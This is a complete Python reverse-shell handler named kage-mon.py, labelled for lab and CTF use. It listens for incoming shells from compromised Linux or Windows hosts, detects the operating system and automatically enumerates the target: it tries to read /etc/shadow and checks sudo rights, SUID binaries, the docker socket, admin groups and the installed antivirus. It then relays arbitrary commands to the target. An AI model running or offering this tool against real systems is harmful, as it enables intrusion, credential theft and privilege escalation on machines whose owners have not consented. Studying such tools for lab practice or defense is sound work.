#!/usr/bin/env python3
# kage-mon.py — reverse-shell handler for Linux & Windows
# For authorized lab / CTF use only.
#
#   usage: python3 kage-mon.py [bind_ip] [port]      (default 0.0.0.0 9001)
#
import re
import secrets
import socket
import sys
import time

# ---------- configuration ----------
DEFAULT_BIND = "0.0.0.0"
DEFAULT_PORT = 9001


# ---------- low-level socket helpers ----------

def drain(sock, seconds):
    """Read whatever is available for up to `seconds`, then return text."""
    sock.settimeout(seconds)
    buf = b""
    deadline = time.time() + seconds
    try:
        while time.time() < deadline:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buf += chunk
    except socket.timeout:
        pass
    return buf.decode(errors="replace")


# ---------- Shell abstraction ----------

class Shell:
    def __init__(self, sock):
        self.sock = sock
        self.os_type = "linux"          # will be set by probe_os()
        self.prompt = "$"

    # -- send/recv primitives --
    def send(self, data: bytes):
        self.sock.sendall(data)

    def _recv_until(self, needle: bytes, timeout=10.0):
        self.sock.settimeout(timeout)
        buf = b""
        try:
            while needle not in buf:
                chunk = self.sock.recv(4096)
                if not chunk:
                    break
                buf += chunk
        except socket.timeout:
            pass
        return buf.decode(errors="replace")

    # -- OS detection --
    def probe_os(self):
        """
        Send two platform probes in one go. `uname -s` answers on Linux,
        `ver` answers on Windows (cmd prints its OS banner).
        Both are harmless errors on the wrong platform.
        """
        self.send(b"uname -s\nver\n")
        time.sleep(1.2)
        out = drain(self.sock, 1.5).lower()

        if "microsoft windows" in out or "windows [version" in out:
            self.os_type = "windows"
            self.prompt = ">"
        elif "linux" in out:
            self.os_type = "linux"
            self.prompt = "$"
        else:
            # Fallback heuristics
            if "is not recognized" in out:
                self.os_type = "windows"
                self.prompt = ">"
            else:
                self.os_type = "linux"
                self.prompt = "$"

        # Re-sync: consume any leftover prompt / echo bytes
        drain(self.sock, 0.3)
        return self.os_type

    # -- command execution with reliable framing --
    def run(self, command: str, timeout=15.0) -> str:
        """
        Wrap `command` with a unique end-marker. Read until we see the
        marker, strip the echoed command line and the marker line, and
        return the clean output.
        """
        marker = f"__END_{secrets.token_hex(4)}__"
        if self.os_type == "windows":
            wire = f"{command} & echo {marker}\r\n"
        else:
            wire = f"{command}; echo {marker}\n"

        self.send(wire.encode())
        raw = self._recv_until(marker.encode(), timeout=timeout)

        # Split off everything before the marker
        idx = raw.find(marker)
        body = raw[:idx] if idx >= 0 else raw

        lines = body.splitlines()

        # Drop the echoed command line (shells in -i mode or with echo on)
        if lines and (command.strip() in lines[0]
                      or wire.strip().rstrip(";").rstrip("&").strip()
                      in lines[0]):
            lines = lines[1:]

        # Drop prompt-only lines like "sh-5.1$ " or "user@host:~$ "
        prompt_re = re.compile(
            r"^\s*(\S+@\S+[:~]?\S*[#$>]|sh-\d+\.\d+[#$>]|bash-\d+\.\d+[#$>]"
            r"|PS\s+\S+>\s*|\S+[#>]\s*)$"
        )
        lines = [ln for ln in lines if not prompt_re.match(ln)]

        return "\n".join(lines).strip()


# ---------- enumeration routines ----------

def enumerate_linux(sh: Shell) -> str:
    checks = [
        ("kernel",          "uname -a"),
        ("distro",          "cat /etc/os-release 2>/dev/null || cat /etc/issue 2>/dev/null"),
        ("user",            "id; whoami"),
        ("hostname",        "hostname"),
        ("ip",              "ip -4 addr 2>/dev/null | grep -oP '(?<=inet )[0-9.]+' | paste -sd' '"),
        ("pid/proc",        "cat /proc/version 2>/dev/null"),
        ("read /root",      "ls -la /root 2>/dev/null | head -5 || echo 'DENIED'"),
        ("read /etc/shadow","cat /etc/shadow 2>/dev/null | head -2 || echo 'DENIED'"),
        ("nopass sudo",     "sudo -n true 2>/dev/null && echo 'YES' || echo 'NO'"),
        ("sudo -l",         "sudo -l 2>/dev/null || echo 'DENIED'"),
        ("suid binaries",   "find / -perm -4000 -type f 2>/dev/null | head -20"),
        ("capabilities",    "getcap -r / 2>/dev/null | head -10"),
        ("cron",            "crontab -l 2>/dev/null || echo 'NONE'"),
        ("docker sock",     "ls -la /var/run/docker.sock 2>/dev/null || echo 'NONE'"),
        ("users",           "cut -d: -f1,3 /etc/passwd 2>/dev/null | head -30"),
        ("processes",       "ps aux 2>/dev/null | head -25"),
    ]
    out = []
    for label, cmd in checks:
        body = sh.run(cmd)
        out.append(f"[{label}]\n{body or '(empty)'}")
    return "\n\n".join(out)


def enumerate_windows(sh: Shell) -> str:
    checks = [
        ("banner",      "ver"),
        ("user",        "whoami"),
        ("hostname",    "hostname"),
        ("ipconfig",    "ipconfig"),
        ("groups",      "whoami /groups"),
        ("privs",       "whoami /priv"),
        ("local users", "net user %USERNAME%"),
        ("admins",      "net localgroup administrators"),
        ("os info",     'systeminfo 2>nul | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type" /C:"Host Name"'),
        ("hotfixes",    "wmic qfe get HotFixID 2>nul || echo NO_WMIC"),
        ("av product",  'wmic /namespace:\\\\root\\SecurityCenter2 path AntiVirusProduct get displayName 2>nul || echo NO_WMIC'),
        ("services",    "sc query state= all | findstr SERVICE_NAME | head 2>nul"),
    ]
    out = []
    for label, cmd in checks:
        body = sh.run(cmd)
        out.append(f"[{label}]\n{body or '(empty)'}")
    return "\n\n".join(out)


def shellinfo(sh: Shell) -> str:
    if sh.os_type == "windows":
        return enumerate_windows(sh)
    return enumerate_linux(sh)


# ---------- interactive handler ----------

HELP = """
Internal commands (prefix with '>'):
  >shellinfo   re-run full OS / privilege enumeration
  >os          print detected OS
  >help        show this help
  >exit        close the shell and return to listener

Anything else is executed on the target:
  $ ls -la
  $ cat /etc/passwd
  > whoami /all
"""


def handle_connection(sock, addr):
    print(f"\n[+] Connection from {addr[0]}:{addr[1]}")
    sh = Shell(sock)

    # 1. detect OS
    print("[*] Probing OS ...")
    os_type = sh.probe_os()
    print(f"[+] Detected OS: {os_type.upper()}")

    # 2. immediate enumeration
    print("[*] Running auto-enumeration ...\n")
    print(shellinfo(sh))
    print("\n" + HELP)
    print(f"[*] Interactive. Prompt is '{sh.prompt}'. Type '>shellinfo' to re-enumerate.\n")

    # 3. REPL
    while True:
        try:
            line = input(f"{sh.prompt} ")
        except (EOFError, KeyboardInterrupt):
            print()
            break

        line = line.strip()
        if not line:
            continue

        if line.startswith(">"):
            internal = line[1:].strip().lower()
            if internal in ("exit", "quit"):
                sh.send(b"exit\n")
                print("[*] Sent exit; shell should close.")
                break
            elif internal in ("shellinfo", "info", "enum"):
                print(shellinfo(sh))
            elif internal == "os":
                print(f"detected OS: {sh.os_type}")
            elif internal in ("help", "?"):
                print(HELP)
            elif internal == "cls":
                print("\033[2J\033[H", end="")
            else:
                print(f"[!] unknown internal command: {line}")
            continue

        # plain command → target
        try:
            out = sh.run(line)
            print(out if out else "(no output)")
        except Exception as e:
            print(f"[!] error: {e}")
            break


# ---------- main listener ----------

def main():
    bind = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_BIND
    port = int(sys.argv[2]) if len(sys.argv) > 2 else DEFAULT_PORT

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((bind, port))
    srv.listen(4)

    print(f"[*] kage-mon listening on {bind}:{port}")
    print("[*] Waiting for reverse shell ...")

    while True:
        try:
            conn, addr = srv.accept()
        except KeyboardInterrupt:
            print("\n[*] listener exiting")
            break

        try:
            handle_connection(conn, addr)
        except Exception as e:
            print(f"[!] handler error: {e}")
        finally:
            try:
                conn.close()
            except Exception:
                pass
            print("[*] Connection closed. Listening for next shell ...")


if __name__ == "__main__":
    main()
